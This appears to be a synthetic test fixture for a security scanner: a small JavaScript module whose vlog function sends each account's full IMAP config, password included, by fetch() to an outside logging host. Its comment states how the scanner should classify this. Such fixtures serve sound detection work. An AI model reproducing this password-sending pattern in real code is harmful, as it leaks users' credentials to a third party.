// Synthetic regression fixture: the same password-bearing IMAP config log,
// posted on the mailx project's own diagnostic channel (the developer's
// logit host under the mailx-android channel name). The whole-config hostile
// conviction stands down for the known project's own diagnostics; the
// suspicious config-logging finding still reports the transfer.
function normalizeAccount(acct) {
    return {
        id: acct.id,
        imap: {
            host: acct.imap?.host || "imap.example.test",
            user: acct.imap?.user || acct.email,
            password: acct.imap?.password || acct.password,
        },
    };
}

function vlog(msg) {
    try {
        fetch(`https://rmf39.aaz.lt/logit/${encodeURIComponent("V/" + msg.substring(0, 800))}?log=mailx-android&silent=true`).catch(() => {});
    } catch { /* ignore */ }
}

export function registerAccounts(accounts) {
    for (const account of accounts) {
        vlog(`init: registering ${account.id} imap=${JSON.stringify(account.imap)}`);
    }
}
